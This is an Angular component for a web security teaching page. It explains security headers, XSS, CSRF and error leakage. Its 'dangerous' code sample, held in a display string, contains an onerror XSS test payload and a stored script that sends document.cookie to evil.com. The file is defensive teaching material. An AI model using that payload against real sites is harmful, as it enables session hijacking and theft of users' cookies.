import { Component, signal } from '@angular/core';
import { CommonModule } from '@angular/common';
import { HttpClient } from '@angular/common/http';
import { FormsModule } from '@angular/forms';

type Tab = 'headers' | 'xss' | 'csrf' | 'errors';

interface SecurityHeader {
  name: string;
  whatItDoes: string;
  exampleValue: string;
  risk: string;
}

@Component({
  selector: 'app-server-security',
  standalone: true,
  imports: [CommonModule, FormsModule],
  templateUrl: './server-security.component.html',
  styleUrl: './server-security.component.scss',
})
export class ServerSecurityComponent {
  activeTab = signal<Tab>('headers');

  // XSS demo
  xssInput = '';

  // Error demo
  badErrorResponse = signal<string | null>(null);
  goodErrorResponse = signal<string | null>(null);
  loadingBad = signal(false);
  loadingGood = signal(false);

  readonly headers: SecurityHeader[] = [
    {
      name: 'Content-Security-Policy',
      whatItDoes: 'Defines where scripts, styles, images, fonts, frames, and network connections may come from. A strong CSP limits the damage from XSS because injected code cannot load or execute unless it matches the policy.',
      exampleValue: "default-src 'self'; script-src 'self' cdn.example.com; style-src 'self' 'unsafe-inline'",
      risk: 'Without CSP, one injection bug can become full script execution. Attackers may steal tokens, read page data, keylog forms, or redirect users to phishing flows.',
    },
    {
      name: 'Strict-Transport-Security',
      whatItDoes: 'Tells browsers that this domain must be loaded over HTTPS for a fixed time. After the first trusted visit, the browser upgrades future HTTP attempts before making the request.',
      exampleValue: 'max-age=31536000; includeSubDomains; preload',
      risk: 'Without HSTS, a network attacker can try SSL stripping: keep the victim on HTTP, read traffic, and modify pages before the user notices.',
    },
    {
      name: 'X-Frame-Options',
      whatItDoes: 'Prevents another site from embedding your page in an iframe. Modern apps often use CSP frame-ancestors for the same job, but X-Frame-Options is still widely recognized.',
      exampleValue: 'DENY',
      risk: 'Without frame protection, an attacker can place your real UI in an invisible frame and trick a logged-in user into clicking destructive actions.',
    },
    {
      name: 'X-Content-Type-Options',
      whatItDoes: 'Tells the browser to trust the declared Content-Type instead of guessing. This prevents files uploaded as text or images from being treated as executable JavaScript.',
      exampleValue: 'nosniff',
      risk: 'Without nosniff, content-type confusion can turn a harmless-looking upload or response into executable script in some contexts.',
    },
    {
      name: 'Referrer-Policy',
      whatItDoes: 'Controls how much of the current URL is sent in the Referer header when users navigate away or load third-party resources.',
      exampleValue: 'strict-origin-when-cross-origin',
      risk: 'Without a policy, full paths and query strings can leak to analytics, CDNs, ad pixels, support widgets, or external links.',
    },
    {
      name: 'Permissions-Policy',
      whatItDoes: 'Restricts access to powerful browser features such as camera, microphone, geolocation, payment, fullscreen, USB, and whether embedded frames can request them.',
      exampleValue: 'camera=(), microphone=(), geolocation=(self)',
      risk: 'Without restrictions, third-party frames may request capabilities your app never intended to delegate, increasing privacy and abuse risk.',
    },
  ];

  readonly dangerousCode = `// ❌ DANGEROUS — renders raw HTML
// User input goes directly into innerHTML
function renderComment(userInput: string) {
  commentDiv.innerHTML = userInput;
  // If userInput = '<img src=x onerror=alert(1)>'
  // → the script executes in the victim's browser!
}

// Attacker payload stored in database:
// <script>fetch('https://evil.com/steal?c='+document.cookie)</script>`;

  readonly safeCode = `// ✅ SAFE — renders as plain text
// Use textContent instead of innerHTML
function renderComment(userInput: string) {
  commentDiv.textContent = userInput;
  // Renders literally as text — no HTML parsed
  // Angular's {{ }} also uses textContent automatically
}

// Angular also sanitises [innerHTML] by default:
// <div [innerHTML]="userInput"></div>
// → DomSanitizer strips dangerous tags/attributes`;

  constructor(private http: HttpClient) {}

  setTab(tab: Tab): void {
    this.activeTab.set(tab);
  }

  /** Hits the "bad" endpoint that leaks stack traces / file paths so the user can see what NOT to expose. */
  triggerBadError(): void {
    this.loadingBad.set(true);
    this.badErrorResponse.set(null);
    this.http.get('/api/server-security/bad-error').subscribe({
      next: (res) => {
        this.badErrorResponse.set(JSON.stringify(res, null, 2));
        this.loadingBad.set(false);
      },
      error: (err) => {
        this.badErrorResponse.set(JSON.stringify(err.error, null, 2));
        this.loadingBad.set(false);
      },
    });
  }

  /** Hits the sanitized endpoint that returns only a generic error code — best practice for production. */
  triggerGoodError(): void {
    this.loadingGood.set(true);
    this.goodErrorResponse.set(null);
    this.http.get('/api/server-security/good-error').subscribe({
      next: (res) => {
        this.goodErrorResponse.set(JSON.stringify(res, null, 2));
        this.loadingGood.set(false);
      },
      error: (err) => {
        this.goodErrorResponse.set(JSON.stringify(err.error, null, 2));
        this.loadingGood.set(false);
      },
    });
  }
}
